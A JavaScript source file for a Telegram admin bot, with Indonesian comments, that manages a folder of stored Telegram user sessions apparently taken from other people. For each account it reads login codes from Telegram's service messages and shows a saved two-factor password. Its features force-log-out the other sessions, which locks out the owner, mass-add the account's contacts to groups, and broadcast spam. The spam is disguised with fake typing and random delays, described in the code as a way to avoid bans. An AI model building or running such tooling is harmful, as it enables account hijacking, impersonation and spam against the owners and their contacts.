const axios = require("axios");
const { Telegraf, Markup } = require("telegraf");
const fs = require("fs");
const path = require("path");
const { Api } = require("telegram");

const { botToken, admins } = require("../config");
const { loadClient, joinGroup } = require("../userbots/clientManager");
const { startAddJob } = require("../queue/addQueue");

// ✅ untuk push dari web/server.js
const { setBot } = require("../utils/botPush");

const bot = new Telegraf(botToken);
setBot(bot); // ✅ register instance bot untuk push update

/* ================= ADMIN ONLY ================= */
bot.use(async (ctx, next) => {
  const uid = ctx.from?.id;
  if (!admins.includes(uid)) return;
  return next();
});

/* ================= STATE ================= */
const state = {};
function getState(id) {
  if (!state[id]) state[id] = {};
  return state[id];
}

/* ================= SAFE EDIT (ANTI "message is not modified") ================= */
async function safeEditText(ctx, text, extra) {
  try {
    return await ctx.editMessageText(text, extra);
  } catch (e) {
    const msg = String(
      e?.response?.description || e?.description || e?.message || e
    );

    // ✅ ini error normal kalau refresh tapi konten sama persis
    if (msg.includes("message is not modified")) return;

    // ✅ kadang terjadi kalau message sudah tidak bisa diedit / hilang
    if (msg.includes("message to edit not found")) return;

    // lainnya biar tetap kelihatan (jangan disenyapkan)
    throw e;
  }
}

/* ================= LIST AKUN (SORT BY createdAt) ================= */
function listAccounts() {
  const dir = path.join(__dirname, "../perampok");
  if (!fs.existsSync(dir)) return [];

  const files = fs.readdirSync(dir);

  // session = sumber utama
  const sessions = files
    .filter(f => f.endsWith(".session"))
    .map(f => f.replace(".session", ""));

  const result = [];

  for (const phone of sessions) {
    const jsonPath = path.join(dir, `${phone}.json`);
    const sessionPath = path.join(dir, `${phone}.session`);

    let createdAt = 0;

    // Ambil createdAt dari json kalau ada
    if (fs.existsSync(jsonPath)) {
      try {
        const meta = JSON.parse(fs.readFileSync(jsonPath));
        createdAt = meta.createdAt || 0;
      } catch {}
    }

    // Fallback: waktu file session dibuat/modified
    if (!createdAt && fs.existsSync(sessionPath)) {
      try {
        createdAt = fs.statSync(sessionPath).mtimeMs;
      } catch {}
    }

    result.push({ phone, createdAt });
  }

  // Sort ASC (yang paling awal masuk = nomor 1)
  result.sort((a, b) => a.createdAt - b.createdAt);

  return result;
}

/* ================= RENDER MENU (START/REFRESH) ================= */
const PAGE_SIZE = 50;

async function sendAccountMenu(ctx, edit = false, page = 1) {
  const accounts = listAccounts(); // [{phone, createdAt}]
  const total = accounts.length;

  if (!total) {
    const text = "❌ Belum ada akun terdaftar.";
    if (edit) return safeEditText(ctx, text);
    return ctx.reply(text);
  }

  const totalPages = Math.ceil(total / PAGE_SIZE);
  if (page < 1) page = 1;
  if (page > totalPages) page = totalPages;

  const start = (page - 1) * PAGE_SIZE;
  const end = start + PAGE_SIZE;

  const slice = accounts.slice(start, end);

  const rows = slice.map((acc, idx) => {
    const globalIndex = start + idx + 1; // nomor urut asli
    return [
      Markup.button.callback(`(${globalIndex}) 📱 ${acc.phone}`, `akun:${acc.phone}`),
      Markup.button.callback("❌", `delakun:${acc.phone}`)
    ];
  });

  // ✅ tombol navigasi bawah
  const navRow = [];

  if (page > 1) navRow.push(Markup.button.callback("⬅️ Sebelumnya", `acc_page:${page - 1}`));
  navRow.push(Markup.button.callback("🔄 Refresh", `refresh_accounts:${page}`));
  if (page < totalPages) navRow.push(Markup.button.callback("➡️ Berikutnya", `acc_page:${page + 1}`));

  rows.push(navRow);

  const text = `📱 Daftar akun: (${total} akun)\nHalaman ${page}/${totalPages}`;

  if (edit) {
    return safeEditText(ctx, text, Markup.inlineKeyboard(rows));
  } else {
    return ctx.reply(text, Markup.inlineKeyboard(rows));
  }
}

/* ================= START ================= */
bot.start(async ctx => {
  await sendAccountMenu(ctx, false, 1);
});

/* ================= REFRESH BUTTON ================= */
bot.action(/refresh_accounts:(\d+)/, async ctx => {
  const page = parseInt(ctx.match[1], 10) || 1;

  const s = getState(ctx.from.id);
  s.page = page; // ✅ simpan page terakhir

  // cb query harus dijawab biar UI ga loading lama
  await ctx.answerCbQuery("🔄 Refresh...");

  // ✅ aman walau sama persis
  await sendAccountMenu(ctx, true, page);
});

/* ================= NAVIGASI HALAMAN ================= */
bot.action(/acc_page:(\d+)/, async ctx => {
  const page = parseInt(ctx.match[1], 10) || 1;

  const s = getState(ctx.from.id);
  s.page = page; // ✅ simpan page terakhir

  await ctx.answerCbQuery("📄 Memuat...");
  await sendAccountMenu(ctx, true, page);
});

/* ================= HAPUS AKUN ================= */
bot.action(/delakun:(.+)/, async ctx => {
  const phone = ctx.match[1];
  const base = path.join(__dirname, "../perampok");

  fs.rmSync(path.join(base, `${phone}.session`), { force: true });
  fs.rmSync(path.join(base, `${phone}.json`), { force: true });

  await ctx.answerCbQuery("🗑 Dihapus");
  await ctx.reply(`🗑 Akun ${phone} dihapus`);

  const s = getState(ctx.from.id);
  await sendAccountMenu(ctx, true, s.page || 1); // ✅ refresh list akun tanpa reply /start
});

/* ================= PILIH AKUN (INFO LENGKAP) ================= */
bot.action(/akun:(.+)/, async ctx => {
  const phone = ctx.match[1];
  const s = getState(ctx.from.id);

  s.account = phone;
  s.step = "ACCOUNT_MENU";
  s.page = s.page || 1;

  await ctx.answerCbQuery();

  try {
    const client = await loadClient(phone);

    const contactsRes = await client.invoke(
      new Api.contacts.GetContacts({ hash: 0 })
    );
    const totalContacts = (contactsRes.users || []).length;

    let otp = "Tidak ditemukan";
    try {
      const msgs = await client.getMessages(777000, { limit: 5 });
      for (const m of msgs) {
        const match = m.message?.match(/\b(\d{5,6})\b/);
        if (match) { otp = match[1]; break; }
      }
    } catch {}

    const metaPath = path.join(__dirname, `../perampok/${phone}.json`);
    let last2fa = "-";
    if (fs.existsSync(metaPath)) {
      try {
        const meta = JSON.parse(fs.readFileSync(metaPath));
        last2fa = meta.last2fa || "-";
      } catch {}
    }

    await safeEditText(
      ctx,
`📱 Akun aktif
Nomor: ${phone}
Two-Factor Password: ${last2fa}
Jumlah Kontak: ${totalContacts}
Kode Verifikasi: ${otp}

Pilih menu:`,
      Markup.inlineKeyboard([
        [Markup.button.callback("📣 Broadcast", "menu_broadcast")],
        [Markup.button.callback("👥 Sedot Kontak", "menu_add_group")],
        [Markup.button.callback("🗑 Hapus Sesi Lain", "menu_logout_others")],
        [Markup.button.callback("⬅️ Kembali", "menu_back")]
      ])
    );

  } catch (e) {
    console.log("INFO ERROR:", e.message);
    await ctx.reply("❌ Gagal mengambil info akun");
  }
});

/* ================= MENU ================= */

bot.action("add_nonmutual_manual", async ctx => {
  const s = getState(ctx.from.id);
  await ctx.answerCbQuery();

  s.step = "WAIT_NONMUTUAL_LIST";

  await ctx.reply(
    "😈 Kirim list target (username/userId/link), 1 per baris.\n" +
    "Contoh:\n@user1\n@user2\n123456789\nhttps://t.me/user3\n\n" +
    "⚠️ Pastikan ini orang yang *udah minta* di-add. Nanti ada preview + confirm."
  );
});

bot.action("menu_back", async ctx => {
  const s = getState(ctx.from.id);
  s.step = null;

  await ctx.answerCbQuery();
  await sendAccountMenu(ctx, true, s.page || 1);
});

bot.action("menu_add_group", async ctx => {
  const s = getState(ctx.from.id);
  s.step = "WAIT_GROUP";
  await ctx.answerCbQuery();
  await ctx.reply("🔗 Kirim link atau username grup:");
});

bot.action("menu_broadcast", async ctx => {
  const s = getState(ctx.from.id);
  s.step = "WAIT_BROADCAST_MESSAGE";
  await ctx.answerCbQuery();
  await ctx.reply(`📣 Kirim pesan yang ingin di-broadcast:`);
});

bot.action("menu_logout_others", async ctx => {
  const s = getState(ctx.from.id);
  await ctx.answerCbQuery();
  try {
    const client = await loadClient(s.account);
    await client.invoke(new Api.auth.ResetAuthorizations());
    await ctx.reply("🗑 Semua sesi lain berhasil dihapus");
  } catch {
    await ctx.reply("❌ Gagal menghapus sesi lain");
  }
});

/* ================= MESSAGE HANDLER ================= */

function normalizeTargetLine(x) {
  x = String(x || "").trim();
  if (!x) return null;

  // buang prefix link t.me
  x = x.replace("https://t.me/", "")
       .replace("http://t.me/", "")
       .replace("t.me/", "")
       .trim();

  // buang slash sisa
  x = x.replace(/\//g, "").trim();

  // hapus @
  if (x.startsWith("@")) x = x.slice(1);

  // numeric id
  if (/^\d+$/.test(x)) return x;

  // username telegram valid
  if (/^[a-zA-Z0-9_]{3,32}$/.test(x)) return x;

  return null;
}

async function downloadBotPhoto(ctx, fileId) {
  const fileLink = await ctx.telegram.getFileLink(fileId);

  const uploadDir = path.join(__dirname, "../uploads");
  if (!fs.existsSync(uploadDir)) {
    fs.mkdirSync(uploadDir, { recursive: true });
  }

  const filePath = path.join(
    uploadDir,
    `${Date.now()}_${path.basename(fileLink.pathname)}`
  );

  const res = await axios.get(fileLink.href, { responseType: "stream" });

  await new Promise((resolve, reject) => {
    const w = fs.createWriteStream(filePath);
    res.data.pipe(w);
    w.on("finish", resolve);
    w.on("error", reject);
  });

  return filePath;
}

bot.on("message", async ctx => {
  // ===============================
  // PATCH FOTO UNTUK SINGLE BROADCAST
  // ===============================
  if (ctx.message?.photo) {
    try {
      const photo = ctx.message.photo[ctx.message.photo.length - 1];
      const localPath = await downloadBotPhoto(ctx, photo.file_id);
      ctx.message.photoPath = localPath;
    } catch (e) {
      console.log("Download photo failed:", e.message);
    }
  }

  // ✅ TAMBAHKAN INI
  const s = getState(ctx.from.id);

  // ===== KODE LAMA DI BAWAH INI TIDAK DIUBAH =====

  // ===== Non-mutual semi manual: terima list =====
  if (s.step === "WAIT_NONMUTUAL_LIST") {
    const raw = ctx.message.text || "";
    const lines = raw.split(/\r?\n/).map(normalizeTargetLine).filter(Boolean);

    const uniq = [...new Set(lines)];

    if (!uniq.length) {
      await ctx.reply("❌ List kosong / format salah. Kirim lagi ya (1 baris 1 target).");
      return;
    }

    const HARD_CAP = 30; // biar aman & gak kebablasan
    s.nonMutualTargets = uniq.slice(0, HARD_CAP);

    s.step = "WAIT_NONMUTUAL_CONFIRM";

    await ctx.reply(
      `🧾 Preview target: ${s.nonMutualTargets.length} (max ${HARD_CAP})\n` +
      `Contoh:\n` +
      s.nonMutualTargets.slice(0, 10).map(t => `- ${t}`).join("\n") +
      `\n\nKetik: IZIN\nuntuk mulai. Atau ketik: BATAL`
    );
    return;
  }

  // ===== Non-mutual semi manual: confirm =====
  if (s.step === "WAIT_NONMUTUAL_CONFIRM") {
    const txt = (ctx.message.text || "").trim().toUpperCase();

    if (txt === "BATAL") {
      s.step = "READY_ADD";
      await ctx.reply("❌ Dibatalkan. Kamu bisa pilih mode lain.");
      return;
    }

    if (txt !== "IZIN") {
      await ctx.reply("⚠️ Ketik IZIN untuk mulai, atau BATAL untuk cancel.");
      return;
    }

    s.step = "ADDING";
    await ctx.reply("🚀 Proses semi-manual dimulai...");

    startAddJob({
      chatId: ctx.chat.id,
      ctx,
      account: s.account,
      users: s.nonMutualTargets, // array string: username / id
      group: s.group,
      mode: "manual_targets"
    });

    return;
  }

  // ===== Broadcast =====
  if (s.step === "WAIT_BROADCAST_MESSAGE") {
    s.broadcastMessage = ctx.message;
    s.step = "WAIT_BROADCAST_TARGET";

    await ctx.reply(
      `Pilih target broadcast:`,
      Markup.inlineKeyboard([
        [Markup.button.callback("1️⃣ Semua kontak", "bc_all")],
        [Markup.button.callback("2️⃣ Kontak mutual", "bc_mutual")],
        [Markup.button.callback("3️⃣ Aktif 7 hari", "bc_active7")],
        [Markup.button.callback("❌ Batal", "bc_cancel")]
      ])
    );
    return;
  }

  // ===== Add kontak =====
  if (s.step === "WAIT_GROUP") {
    s.group = ctx.message.text;
    s.step = "JOINING";

    await ctx.reply("🚪 Akun sedang join ke grup...");

    try {
      await joinGroup(s.account, s.group);
      await ctx.reply("✅ Akun berhasil join grup");

      const client = await loadClient(s.account);
      const res = await client.invoke(new Api.contacts.GetContacts({ hash: 0 }));
      const users = res.users || [];

      const now = Math.floor(Date.now() / 1000);
      const mutual = users.filter(u => u.mutualContact);
      const active7 = mutual.filter(
        u => u.status?.wasOnline && now - u.status.wasOnline <= 7 * 86400
      );

      s.mutual = mutual;
      s.active7 = active7;

      await ctx.reply(
`📊 Analisis kontak selesai
Total: ${users.length}
Mutual: ${mutual.length}
Aktif ≤7 hari: ${active7.length}

Pilih mode penambahan:`,
        Markup.inlineKeyboard([
          [Markup.button.callback("➕ Semua Mutual", "add_all")],
          [Markup.button.callback("➕ Mutual Aktif 7 Hari", "add_active7")],
          [Markup.button.callback("😈 Non-mutual (Semi Manual)", "add_nonmutual_manual")],
          [Markup.button.callback("❌ Batal", "cancel")]
        ])
      );

      s.step = "READY_ADD";
    } catch {
      s.step = null;
      await ctx.reply("❌ Gagal join atau analisis grup");
    }
    return;
  }
});

/* ================= ADD CONTACT ================= */
bot.action("add_all", async ctx => {
  const s = getState(ctx.from.id);
  await ctx.answerCbQuery();

  s.step = "ADDING";
  await ctx.reply("🚀 Proses add kontak dimulai");

  startAddJob({
    chatId: ctx.chat.id,
    ctx,
    account: s.account,
    users: s.mutual,
    group: s.group
  });
});

bot.action("add_active7", async ctx => {
  const s = getState(ctx.from.id);
  await ctx.answerCbQuery();

  s.step = "ADDING";
  await ctx.reply("🚀 Proses add kontak dimulai");

  startAddJob({
    chatId: ctx.chat.id,
    ctx,
    account: s.account,
    users: s.active7,
    group: s.group
  });
});

/* ================= BROADCAST (ORIGINAL MANUAL) ================= */
async function startBroadcastJob(ctx, mode, phone) {
  const s = getState(ctx.from.id);
  const { disconnectClient } = require("../userbots/clientManager");

  try {
    const client = await loadClient(phone);

    const res = await client.invoke(
      new Api.contacts.GetContacts({ hash: 0 })
    );

    let targets = res.users || [];
    const now = Math.floor(Date.now() / 1000);

    if (mode === "mutual") {
      targets = targets.filter(u => u.mutualContact);
    }

    if (mode === "active7") {
      targets = targets.filter(
        u =>
          u.mutualContact &&
          u.status?.wasOnline &&
          now - u.status.wasOnline <= 7 * 86400
      );
    }

    let sent = 0;
    for (const u of targets) {
      try {
        // 1. Tambahkan status "Sedang Mengetik" agar terlihat seperti manusia
        await client.invoke(new Api.messages.SetTyping({
          peer: u.id,
          action: new Api.SendMessageTypingAction()
        }));

        // 2. Beri jeda sebentar seolah-olah sedang mengetik (0.5 detik)
        await new Promise(r => setTimeout(r, 500));

        // 3. Kirim Pesan (Teks atau Foto)
        if (s.broadcastMessage?.text) {
          await client.sendMessage(u.id, { message: s.broadcastMessage.text });
        } else if (s.broadcastMessage?.photoPath) {
          await client.sendFile(u.id, {
            file: s.broadcastMessage.photoPath,
            caption: s.broadcastMessage.caption || ""
          });
        }

        sent++;

        // Ini kunci agar tidak terkena ban karena pola yang terlalu rapi
        const jedaAcak = Math.floor(Math.random() * (700 - 300 + 1) + 300); 
        console.log(`[BC] Terkirim ke ${u.id}, jeda: ${jedaAcak}ms`);
        await new Promise(r => setTimeout(r, jedaAcak)); 

      } catch (err) {
        console.log(`Gagal kirim ke ${u.id}:`, err.message);
        
        // Jika terkena FLOOD_WAIT (limit dari Telegram), sebaiknya hentikan proses
        if (err.message.includes("FLOOD_WAIT")) {
            await ctx.reply("⚠️ Terkena Limit Telegram (Flood Wait). Proses dihentikan.");
            break; 
        }
      }
    }

    // --- BAGIAN OTOMATISASI MENU ---
    
    // 1. Berikan laporan akhir
    await ctx.reply(`✅ <b>Broadcast Selesai</b>\n📱 Nomor: <code>${phone}</code>\n📊 Terkirim: ${sent}/${targets.length}`, { parse_mode: 'HTML' });

    // 2. Reset state agar user tidak terjebak di mode broadcast
    s.step = "ACCOUNT_MENU"; // Kembalikan ke step menu
    s.broadcastMessage = null;

    // 3. Langsung tampilkan menu akun (User tidak perlu /start lagi)
    await sendAccountMenu(ctx, false, s.page || 1);

  } catch (error) {
    await ctx.reply("❌ Terjadi kesalahan: " + error.message);
  } finally {
    // 4. Putus koneksi di background (akhir sekali)
    // Gunakan setTimeout agar tidak mengganggu pengiriman pesan menu di atas
    setTimeout(async () => {
      await disconnectClient(phone).catch(() => {});
    }, 1000);
  }
}

bot.action("bc_all", async ctx => {
  const s = getState(ctx.from.id);
  const phone = s.account; // 🔒 KUNCI DI SINI

  await ctx.answerCbQuery();
  await ctx.reply("🚀 Broadcast ke semua kontak dimulai");

  startBroadcastJob(ctx, "all", phone);
});

bot.action("bc_mutual", async ctx => {
  const s = getState(ctx.from.id);
  const phone = s.account;

  await ctx.answerCbQuery();
  await ctx.reply("🚀 Broadcast ke kontak mutual dimulai");

  startBroadcastJob(ctx, "mutual", phone);
});

bot.action("bc_active7", async ctx => {
  const s = getState(ctx.from.id);
  const phone = s.account;

  await ctx.answerCbQuery();
  await ctx.reply("🚀 Broadcast ke kontak aktif 7 hari dimulai");

  startBroadcastJob(ctx, "active7", phone);
});

bot.action("bc_cancel", async ctx => {
  const s = getState(ctx.from.id);
  s.step = null;
  s.broadcastMessage = null;
  await ctx.answerCbQuery("Dibatalkan");
  await sendAccountMenu(ctx, true, s.page || 1);
});

function sleep(ms) {
  return new Promise(r => setTimeout(r, ms));
}

bot.action("cancel", async ctx => {
  const s = getState(ctx.from.id);

  // 1) biar tombol nggak loading
  await ctx.answerCbQuery("Dibatalkan");

  // reset state
  s.step = "ACCOUNT_MENU";
  s.nonMutualTargets = null;

  // 2) kirim notif dulu
  const sent = await ctx.reply("❌ Proses dibatalkan.");

  // 3) tunggu sebentar lalu hapus notif
  await sleep(1500);
  await ctx.telegram
    .deleteMessage(ctx.chat.id, sent.message_id)
    .catch(() => {});

  // 4) balik ke list nomor (edit message yang sedang ditampilkan)
  //    pakai sendAccountMenu versi kamu yang sudah safeEditText
  await sendAccountMenu(ctx, true, s.page || 1);
});

/* ================= START ================= */
bot.launch().then(() => {
  console.log("🤖 Bot siap & stabil");
});
